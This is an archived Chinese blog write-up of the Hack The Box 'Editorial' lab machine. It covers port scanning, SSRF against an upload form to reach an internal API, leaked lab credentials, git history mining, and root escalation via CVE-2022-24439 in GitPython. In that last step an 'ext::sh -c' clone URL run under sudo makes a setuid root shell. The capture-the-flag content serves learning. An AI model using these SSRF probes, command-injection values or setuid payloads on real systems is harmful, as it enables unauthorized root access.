---
title: HTB Editorial
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/07/htb-editorial
published_at: '2026-09-07'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 'HTB Editorial Abuot: Editorial is an eas…'
license: 版权归原作者所有
content_hash: sha256:9b86800a6bd87557b24e2c812d01048b29c54f675097b193d28b6b1ba9ac4b3a
---

> **原文标题**：HTB Editorial
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/07/htb-editorial>
> **发布日期**：2026-09-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月7日2026年9月7日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Editorial

Abuot:

`Editorial` is an easy difficulty Linux machine that features a publishing web application vulnerable to `Server-Side Request Forgery (SSRF)`. This vulnerability is leveraged to gain access to an internal running API, which is then leveraged to obtain credentials that lead to `SSH` access to the machine. Enumerating the system further reveals a Git repository that is leveraged to reveal credentials for a new user. The `root` user can be obtained by exploiting [CVE-2022-24439](https://nvd.nist.gov/vuln/detail/CVE-2022-24439) and the sudo configuration.

## 信息收集

How many TCP ports are listening on Editorial?

tcp端口扫描：

```bash
sudo nmap --mim-rate 10000 -p- 10.129.65.149
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 -p- 10.129.65.149
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-06 15:09 +0800
Nmap scan report for 10.129.65.149
Host is up (7.7s latency).
Not shown: 64152 filtered tcp ports (no-response), 1381 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 24.53 seconds
```

2个TCP端口

What is the primary domain name used by the webserver on editorial box?

详细TCP端口扫描：

```bash
sudo nmap -sT -sC -sV -O -p22,80,9001 10.129.65.149

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sC -sV -O -p22,80,9001 10.129.65.149
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-06 15:12 +0800
Nmap scan report for 10.129.65.149
Host is up (0.73s latency).

PORT     STATE  SERVICE    VERSION
22/tcp   open   ssh        OpenSSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0d:ed:b2:9c:e2:53:fb:d4:c8:c1:19:6e:75:80:d8:64 (ECDSA)
|_  256 0f:b9:a7:51:0e:00:d5:7b:5b:7c:5f:bf:2b:ed:53:a0 (ED25519)
80/tcp   open   http       nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editorial.htb
9001/tcp closed tor-orport
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 45.69 seconds
```

http://editorial.htb是其对应ip，是linux系统Ubutun.

增加/etc/hosts的修改：

```bahs
sudo nano /etc/hosts
```

What relative endpoint on the webserver can cause the server to generate an outbound HTTP request?

Web服务器上的哪个相对端点会导致服务器发起出站HTTP请求？

来一下漏洞脚本扫描看看有没有收获：

```bash
sudo nmap --script=vuln -p22,80 10.129.65.149
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --script=vuln -p22,80 10.129.65.149
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-06 15:18 +0800
Nmap scan report for editorial.htb (10.129.65.149)
Host is up (0.49s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
| http-fileupload-exploiter:
|
|     Couldn't find a file-type field.
|
|     Couldn't find a file-type field.
|
|     Couldn't find a file-type field.
|
|     Couldn't find a file-type field.
|
|_    Couldn't find a file-type field.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=editorial.htb
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://editorial.htb:80/upload
|     Form id:
|_    Form action: /upload
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.

Nmap done: 1 IP address (1 host up) scanned in 192.53 seconds
```

显示可能有CSRF,有可能是误报。

100个常见UDP端口扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 10.129.65.149
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-06 15:18 +0800
Nmap scan report for editorial.htb (10.129.65.149)
Host is up (2.3s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc

Nmap done: 1 IP address (1 host up) scanned in 122.98 seconds
```

80端口的服务：

![image-20260906152108441](./images/02.webp)

从80端口入手：

主页语句大致意思：

```bash
向上时光出版社
充满情感、思绪与灵感的一年。尽数凝于素白纸页之上。
“我一直想象天堂应该是图书馆的模样。”——豪尔赫·路易斯·博尔赫斯
```

![image-20260906152546538](./images/03.webp)

这个路径下可以提交URL，也可以上传文件。

尝试一下,没有反应。（原因是我没有点击preview,也同时上传了文件）

尝试一下目录爆破：

```bash
gobuster dir -u 'http://editorial.htb' --wordlist=/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 100
```

没有扫描到新的目录：

![image-20260906214128845](./images/04.webp)

继续看80端口：

![image-20260906213652533](./images/05.webp)

怀疑这里存在SSRF,或者文件上传漏洞。

Cover URL related to your book or ——>对应文件上传

用Python托管一下本地文件：

```bash
python -m http.server 9001
```

或者gophers:

```bash
gophers -p 9001
```

有GET日志：

![image-20260906214035349](./images/06.webp)

有GET记录：

![image-20260906214446625](./images/07.webp)

得到：

![image-20260906214253150](./images/08.webp)

因此抓包来看看：

http://editorial.htb/upload

![image-20260906214647224](./images/09.webp)

此处证明存在SSRF漏洞，前面扫描只有两个TCP端口开放，因而在此目标就是探测内网当中可能开放的服务

127.0.0.1:11端口，返回的图片

![image-20260906214930290](./images/10.webp)

![image-20260906215012181](./images/11.webp)

切换80，返回的图片也是与11同一张，但是不同的是响应时间变长了很多，本身80端口就是nigx占用的服务。

继续尝试其它端口，13，14，55这些，响应时间比80端口快，很可能证明这些端口本身没有被占用。

那么接下来对内网服务端口进行探测，尝试100个常用端口，这也是我在UDP扫描常用的参数‘100’,端口信息可以从网上下载，这里我从nmap提取：

```bash
nmap -sT --top-ports 100 -vvv 127.0.0.1
```

![image-20260906215734134](./images/12.webp)

保存结果，然后只保留数字：

```bash
grep tcp top_ports.nmap | awk -F '/' '{print$1}'|tee top_ports100.txt
```

拿去BP探测，观察响应时间长的：

![image-20260906221120706](./images/13.webp)

80端口（没有添加端口就是默认80）响应时间很长，80：

![image-20260906221343622](./images/14.webp)

5000端口响应图片名称变化：

![image-20260906221926130](./images/15.webp)

直接访问会返回404，再次到repeater里访问5000端口，得到新的图片变化：

![image-20260906222102495](./images/16.webp)

有json数据，使用jq工具来自动化解析json:

![image-20260906222510811](./images/17.webp)

```bash
{
  "messages": [
    {
      "promotions": {
        "description": "Retrieve a list of all the promotions in our library.",
        "endpoint": "/api/latest/metadata/messages/promos",
        "methods": "GET"
      }
    },
    {
      "coupons": {
        "description": "Retrieve the list of coupons to use in our library.",
        "endpoint": "/api/latest/metadata/messages/coupons",
        "methods": "GET"
      }
    },
    {
      "new_authors": {
        "description": "Retrieve the welcome message sended to our new authors.",
        "endpoint": "/api/latest/metadata/messages/authors",
        "methods": "GET"
      }
    },
    {
      "platform_use": {
        "description": "Retrieve examples of how to use the platform.",
        "endpoint": "/api/latest/metadata/messages/how_to_use_platform",
        "methods": "GET"
      }
    }
  ],
  "version": [
    {
      "changelog": {
        "description": "Retrieve a list of all the versions and updates of the api.",
        "endpoint": "/api/latest/metadata/changelog",
        "methods": "GET"
      }
    },
    {
      "latest": {
        "description": "Retrieve the last version of api.",
        "endpoint": "/api/latest/metadata",
        "methods": "GET"
      }
    }
  ]
}
```

继续查看剩下的结构还是一样的：

![image-20260906222647176](./images/18.webp)

那就顺着5000给的json路径来查看有无信息：

![image-20260906222828389](./images/19.webp)

没有返回有效信息：

![image-20260906223039977](./images/20.webp)

尝试/api/latest/metadata/messages/coupons：

![image-20260906223138394](./images/21.webp)

```bash
[
  {
    "2anniversaryTWOandFOURread4": {
      "contact_email_2": "[email protected]",
      "valid_until": "12/02/2024"
    }
  },
  {
    "frEsh11bookS230": {
      "contact_email_2": "[email protected]",
      "valid_until": "31/11/2023"
    }
  }
]
```

尝试/api/latest/metadata/messages/authors：

![image-20260906223356220](./images/22.webp)

```bash
{
  "template_mail_message": "Welcome to the team! We are thrilled to have you on board and cant wait to see the incredible content youll bring to the table.
  Your login credentials for our internal forum and authors site are:
  Username: dev
  Password: dev080217_devAPI!@
  Please be sure to change your password as soon as possible for security purposes.
  Dont hesitate to reach out if you have any questions or ideas - were always here to support you.
  Best regards, Editorial Tiempo Arriba Team."
}
```

这个账号密码很可能就是ssh登录凭据。

去ssh:

![image-20260907084743669](./images/23.webp)

查看权限：

```bash
sudo -l
dev@editorial:~$ sudo -l
[sudo] password for dev:
Sorry, user dev may not run sudo on editorial.
```

看看getcap:

![image-20260907090701881](./images/24.webp)

```bahs
getcap -r ./ 2>/dev/null
```

看看自动任务：

```bash
cat /etc/crontab
```

![image-20260907090757023](./images/25.webp)

没有可利用的点，看看家目录：

![image-20260907090949454](./images/26.webp)

看看apps:

```bash
dev@editorial:~$ cd apps
dev@editorial:~/apps$ ls -la
total 12
drwxrwxr-x 3 dev dev 4096 Jun  5  2024 .
drwxr-x--- 4 dev dev 4096 Jun  5  2024 ..
drwxr-xr-x 8 dev dev 4096 Jun  5  2024 .git
dev@editorial:~/apps$ cd .git
dev@editorial:~/apps/.git$ ls -la
total 56
drwxr-xr-x  8 dev dev 4096 Jun  5  2024 .
drwxrwxr-x  3 dev dev 4096 Jun  5  2024 ..
drwxr-xr-x  2 dev dev 4096 Jun  5  2024 branches
-rw-r--r--  1 dev dev  253 Jun  4  2024 COMMIT_EDITMSG
-rw-r--r--  1 dev dev  177 Jun  4  2024 config
-rw-r--r--  1 dev dev   73 Jun  4  2024 description
-rw-r--r--  1 dev dev   23 Jun  4  2024 HEAD
drwxr-xr-x  2 dev dev 4096 Jun  5  2024 hooks
-rw-r--r--  1 dev dev 6163 Jun  4  2024 index
drwxr-xr-x  2 dev dev 4096 Jun  5  2024 info
drwxr-xr-x  3 dev dev 4096 Jun  5  2024 logs
drwxr-xr-x 70 dev dev 4096 Jun  5  2024 objects
drwxr-xr-x  4 dev dev 4096 Jun  5  2024 refs
```

探索：

```bash
dev@editorial:~/apps/.git$ cat COMMIT_EDITMSG
fix: bugfix in api port endpoint
# Please enter the commit message for your changes. Lines starting
# with '#' will be ignored, and an empty message aborts the commit.
#
# On branch master
# Changes to be committed:
#   modified:   app_editorial/app.py
```

说有app.py在branch

```bash
dev@editorial:~/apps/.git$ cat HEAD
ref: refs/heads/master
dev@editorial:~/apps/.git$ cd branches
dev@editorial:~/apps/.git/branches$ ls
dev@editorial:~/apps/.git/branches$ ls -la
total 8
drwxr-xr-x 2 dev dev 4096 Jun  5  2024 .
drwxr-xr-x 8 dev dev 4096 Jun  5  2024 ..
```

再继续看看：

```bash
dev@editorial:~/apps/.git/logs$ cat HEAD
0000000000000000000000000000000000000000 3251ec9e8ffdd9b938e83e3b9fbf5fd1efa9bbb8 dev-carlos.valderrama <[email protected]> 1682905723 -0500   commit (initial): feat: create editorial app
3251ec9e8ffdd9b938e83e3b9fbf5fd1efa9bbb8 1e84a036b2f33c59e2390730699a488c65643d28 dev-carlos.valderrama <[email protected]> 1682905870 -0500   commit: feat: create api to editorial info
1e84a036b2f33c59e2390730699a488c65643d28 b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae dev-carlos.valderrama <[email protected]> 1682906108 -0500   commit: change(api): downgrading prod to dev
b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae dfef9f20e57d730b7d71967582035925d57ad883 dev-carlos.valderrama <[email protected]> 1682906471 -0500   commit: change: remove debug and update api port
dfef9f20e57d730b7d71967582035925d57ad883 8ad0f3187e2bda88bba85074635ea942974587e8 dev-carlos.valderrama <[email protected]> 1682906661 -0500   commit: fix: bugfix in api port endpoint
```

逛了一圈.git没有有效信息，家目录下还有其它用户：

```bahs
dev@editorial:/home$ ls -la
total 16
drwxr-xr-x  4 root root 4096 Jun  5  2024 .
drwxr-xr-x 18 root root 4096 Jun  5  2024 ..
drwxr-x---  4 dev  dev  4096 Jun  5  2024 dev
drwxr-x---  5 prod prod 4096 Jun  5  2024 prod
```

没办法了，查看进程，看看能不能找到源码：

```bash
ps -aux
```

![image-20260907092923291](./images/27.webp)

寻到地址，app被封装成模块了，我们去找lib（花费了一点时间想到这个）

让我们看看，花费了一点时间，终于找到了;

```bash
dev@editorial:/usr/local/bin$ find -name python 2>/dev/null
dev@editorial:/usr/local/bin$ find -name python
dev@editorial:/usr/local/bin$ ls -la |grep python
dev@editorial:/usr/local/bin$ cd ..
dev@editorial:/usr/local$ ls
bin  etc  games  include  lib  man  sbin  share  src
dev@editorial:/usr/local$ cd lib
dev@editorial:/usr/local/lib$ ls -la
total 12
drwxr-xr-x  3 root root 4096 Jun  5  2024 .
drwxr-xr-x 10 root root 4096 Jun  5  2024 ..
drwxr-xr-x  3 root root 4096 Jun  5  2024 python3.10
dev@editorial:/usr/local/lib$ cd python3.10
dev@editorial:/usr/local/lib/python3.10$ ls -la
total 12
drwxr-xr-x  3 root root 4096 Jun  5  2024 .
drwxr-xr-x  3 root root 4096 Jun  5  2024 ..
drwxr-xr-x 18 root root 4096 Jun  5  2024 dist-packages
dev@editorial:/usr/local/lib/python3.10$ cd dist-packages
dev@editorial:/usr/local/lib/python3.10/dist-packages$ ls -la
total 72
drwxr-xr-x 18 root root 4096 Jun  5  2024 .
drwxr-xr-x  3 root root 4096 Jun  5  2024 ..
drwxr-xr-x  4 root root 4096 Jun  5  2024 flask
drwxr-xr-x  2 root root 4096 Jun  5  2024 Flask-2.2.2.dist-info
drwxr-xr-x  7 root root 4096 Jun  5  2024 git
drwxr-xr-x  6 root root 4096 Jun  5  2024 gitdb
drwxr-xr-x  2 root root 4096 Jun  5  2024 gitdb-4.0.10.dist-info
drwxr-xr-x  2 root root 4096 Jun  5  2024 GitPython-3.1.29.dist-info
drwxr-xr-x  7 root root 4096 Jun  5  2024 gunicorn
drwxr-xr-x  2 root root 4096 Jun  5  2024 gunicorn-20.1.0.dist-info
drwxr-xr-x  3 root root 4096 Jun  5  2024 itsdangerous
drwxr-xr-x  2 root root 4096 Jun  5  2024 itsdangerous-2.1.2.dist-info
drwxr-xr-x  3 root root 4096 Jun  5  2024 markupsafe
drwxr-xr-x  2 root root 4096 Jun  5  2024 MarkupSafe-2.1.2.dist-info
drwxr-xr-x  4 root root 4096 Jun  5  2024 smmap
drwxr-xr-x  2 root root 4096 Jun  5  2024 smmap-5.0.0.dist-info
drwxr-xr-x  8 root root 4096 Jun  5  2024 werkzeug
drwxr-xr-x  2 root root 4096 Jun  5  2024 Werkzeug-2.2.2.dist-info
dev@editorial:/usr/local/lib/python3.10/dist-packages$ cd gunicorn
dev@editorial:/usr/local/lib/python3.10/dist-packages/gunicorn$ ls -la
total 184
drwxr-xr-x  7 root root  4096 Jun  5  2024 .
drwxr-xr-x 18 root root  4096 Jun  5  2024 ..
drwxr-xr-x  3 root root  4096 Jun  5  2024 app
-rw-r--r--  1 root root 20521 Jan 31  2023 arbiter.py
-rw-r--r--  1 root root 61423 Jan 31  2023 config.py
-rw-r--r--  1 root root  2289 Jan 31  2023 debug.py
-rw-r--r--  1 root root   919 Jan 31  2023 errors.py
-rw-r--r--  1 root root 14913 Jan 31  2023 glogging.py
drwxr-xr-x  3 root root  4096 Jun  5  2024 http
-rw-r--r--  1 root root   279 Jan 31  2023 __init__.py
drwxr-xr-x  3 root root  4096 Jun  5  2024 instrument
-rw-r--r--  1 root root   171 Jan 31  2023 __main__.py
-rw-r--r--  1 root root  2367 Jan 31  2023 pidfile.py
drwxr-xr-x  2 root root  4096 Jun  5  2024 __pycache__
-rw-r--r--  1 root root  3777 Jan 31  2023 reloader.py
-rw-r--r--  1 root root  6110 Jan 31  2023 sock.py
-rw-r--r--  1 root root  2511 Jan 31  2023 systemd.py
-rw-r--r--  1 root root 18516 Jan 31  2023 util.py
drwxr-xr-x  3 root root  4096 Jun  5  2024 workers
dev@editorial:/usr/local/lib/python3.10/dist-packages/gunicorn$
```

本机存在git，查看git历史log：

```bash
git log
dev@editorial:~/apps/.git/logs/refs/heads$ git log
commit 8ad0f3187e2bda88bba85074635ea942974587e8 (HEAD -> master)
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 21:04:21 2023 -0500

    fix: bugfix in api port endpoint

commit dfef9f20e57d730b7d71967582035925d57ad883
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 21:01:11 2023 -0500

    change: remove debug and update api port

commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev

    * To use development environment.

commit 1e84a036b2f33c59e2390730699a488c65643d28
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 20:51:10 2023 -0500

    feat: create api to editorial info

    * It (will) contains internal info about the editorial, this enable
       faster access to information.

commit 3251ec9e8ffdd9b938e83e3b9fbf5fd1efa9bbb8
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 20:48:43 2023 -0500

    feat: create editorial app

    * This contains the base of this project.
    * Also we add a feature to enable to external authors send us their
       books and validate a future post in our editorial.
```

发现：

```bash
commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev
```

家目录下的prod用户被将全线，查看这个commit:

```bash
dev@editorial:~/apps/.git/logs/refs/heads$ git show b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <[email protected]>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev

    * To use development environment.

diff --git a/app_api/app.py b/app_api/app.py
index 61b786f..3373b14 100644
--- a/app_api/app.py
+++ b/app_api/app.py
@@ -64,7 +64,7 @@ def index():
 @app.route(api_route + '/authors/message', methods=['GET'])
 def api_mail_new_authors():
     return jsonify({
-        'template_mail_message': "Welcome to the team! We are thrilled to have you on board and can't wait to see the incredible content you'll bring to the table.\n\nYour login credentials for our internal forum and authors site are:\nUsername: prod\nPassword: 080217_Producti0n_2023!@\nPlease be sure to change your password as soon as possible for security purposes.\n\nDon't hesitate to reach out if you have any questions or ideas - we're always here to support you.\n\nBest regards, " + api_editorial_name + " Team."
+        'template_mail_message': "Welcome to the team! We are thrilled to have you on board and can't wait to see the incredible content you'll bring to the table.\n\nYour login credentials for our internal forum and authors site are:\nUsername: dev\nPassword: dev080217_devAPI!@\nPlease be sure to change your password as soon as possible for security purposes.\n\nDon't hesitate to reach out if you have any questions or ideas - we're always here to support you.\n\nBest regards, " + api_editorial_name + " Team."
     }) # TODO: replace dev credentials when checks pass

 # -------------------------------
```

Username: prod

Password: 080217_Producti0n_2023!@

来ssh试试：

![image-20260907141415412](./images/28.webp)

看看权限：

```bash
prod@editorial:~$ sudo -l
Matching Defaults entries for prod on editorial:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User prod may run the following commands on editorial:
    (root) /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py *
```

无需root密码就可以拥有权限去以root运行这个文件，看看：

```bash
prod@editorial:~$ cat /opt/internal_apps/clone_changes/clone_prod_change.py
#!/usr/bin/python3

import os
import sys
from git import Repo

os.chdir('/opt/internal_apps/clone_changes')

url_to_clone = sys.argv[1]

r = Repo.init('', bare=True)
r.clone_from(url_to_clone, 'new_changes', multi_options=["-c protocol.ext.allow=always"])
```

引入了git库，在上文当中探索python库，发现了Git-python库：

```bash
drwxr-xr-x  2 root root 4096 Jun  5  2024 GitPython-3.1.29.dist-info
```

毫无疑问入手点就是git-python入手：

```bash
prod@editorial:~$ ls -la /opt/internal_apps/clone_changes/clone_prod_change.py
-rwxr-x--- 1 root prod 256 Jun  4  2024 /opt/internal_apps/clone_changes/clone_prod_change.py
```

有运行权限，对于python有root省份的运行权限。

去搜索Git-python的漏洞利用：

![image-20260907142628972](./images/29.webp)

[CVE-2022-24439: `'ext::sh -c touch% /tmp/pwned'` for remote code execution · Issue #1515 · gitpython-developers/GitPython](https://github.com/gitpython-developers/GitPython/issues/1515)

[Remote Code Execution (RCE) in gitpython | CVE-2022-24439 | Snyk](https://security.snyk.io/vuln/SNYK-PYTHON-GITPYTHON-3113858)

![image-20260907142734138](./images/30.webp)

POC:

```bash
from git import Repo
r = Repo.init('', bare=True)
r.clone_from('ext::sh -c touch% /tmp/pwned', 'tmp', multi_options=["-c protocol.ext.allow=always"])

与可执行python文件对比：
#!/usr/bin/python3

import os
import sys
from git import Repo

os.chdir('/opt/internal_apps/clone_changes')

url_to_clone = sys.argv[1]

r = Repo.init('', bare=True)
r.clone_from(url_to_clone, 'new_changes', multi_options=["-c protocol.ext.allow=always"])
```

```bash
ext::sh -c touch% /tmp/pwned
```

```bash
echo -e '#!/bin/bash\n\ncp /bin/sh /tmp/qingshu\nchown root:root /tmp/qingshu\nchmod 6777 /tmp/qingshu' > /dev/shm/qingshu.sh
```

![image-20260907151122871](./images/31.webp)

```bash
prod@editorial:~$ echo '#!/bin/bash\n\ncp /bin/sh /tmp/qingshu\nchown root:root /tmp/qingshu\nchmod 6777 /tmp/qingshu' > /dev/shm/qingshu.sh
prod@editorial:~$ ls -la /dev/shm
total 8
drwxrwxrwt  2 root root   80 Sep  7 07:20 .
drwxr-xr-x 20 root root 4020 Sep  6 07:03 ..
-rwxrwxr-x  1 prod prod   78 Sep  7 07:08 okk.sh
-rw-rw-r--  1 prod prod   94 Sep  7 07:20 qingshu.sh
```

给权限：

```bash
chmod +x /dev/shm/qingshu.sh
```

运行：

```bash
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c /dev/shm/qingshu.sh'
```

![image-20260907153539956](./images/32.webp)

运行：

```bash
/tmp/qingshu
prod@editorial:/tmp$ ./qingshu
$ whoami
prod
$ exit
prod@editorial:/tmp$ ls -la
total 300
drwxrwxrwt 13 root root   4096 Sep  7 07:35 .
drwxr-xr-x 18 root root   4096 Jun  5  2024 ..
drwxrwxrwt  2 root root   4096 Sep  6 07:03 .font-unix
drwxrwxrwt  2 root root   4096 Sep  6 07:03 .ICE-unix
-rwsrwsrwx  1 root root 125688 Sep  7 07:11 okk
-rwsrwsrwx  1 root root 125688 Sep  7 07:35 qingshu
drwx------  3 root root   4096 Sep  6 07:03 systemd-private-6cd3ca0e9038467ea37d3e7219bd94e1-ModemManager.service-tioh5j
drwx------  3 root root   4096 Sep  6 07:03 systemd-private-6cd3ca0e9038467ea37d3e7219bd94e1-systemd-logind.service-3DXjik
drwx------  3 root root   4096 Sep  6 07:03 systemd-private-6cd3ca0e9038467ea37d3e7219bd94e1-systemd-resolved.service-D8uYhQ
drwx------  3 root root   4096 Sep  6 07:03 systemd-private-6cd3ca0e9038467ea37d3e7219bd94e1-systemd-timesyncd.service-gP3ZDG
drwx------  3 root root   4096 Sep  6 17:07 systemd-private-6cd3ca0e9038467ea37d3e7219bd94e1-upower.service-HccqUK
drwxrwxrwt  2 root root   4096 Sep  6 07:03 .Test-unix
drwx------  2 root root   4096 Sep  6 07:03 vmware-root_797-4257069498
drwxrwxrwt  2 root root   4096 Sep  6 07:03 .X11-unix
drwxrwxrwt  2 root root   4096 Sep  6 07:03 .XIM-unix
prod@editorial:/tmp$ ls -la /bin/sh
lrwxrwxrwx 1 root root 4 Mar 23  2022 /bin/sh -> dash
prod@editorial:/tmp$ ./qingshu -p
# whoami
root
# hostname
```

![image-20260907154340421](./images/33.webp)

![image-20260907154648814](./images/34.webp)

cee1d0146c9f72e2f0d6392775d258af

![image-20260907160332654](./images/35.webp)

我把源码也下载下来了（顺手的事情）

复盘一下下(仔细看看源码)

[HTB Editorial](https://grrchmy.cn/2026/09/07/htb-editorial/)
<https://grrchmy.cn/2026/09/07/htb-editorial/>

作者
:   清屿

发布于
:   2026年9月7日

更新于
:   2026年9月7日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
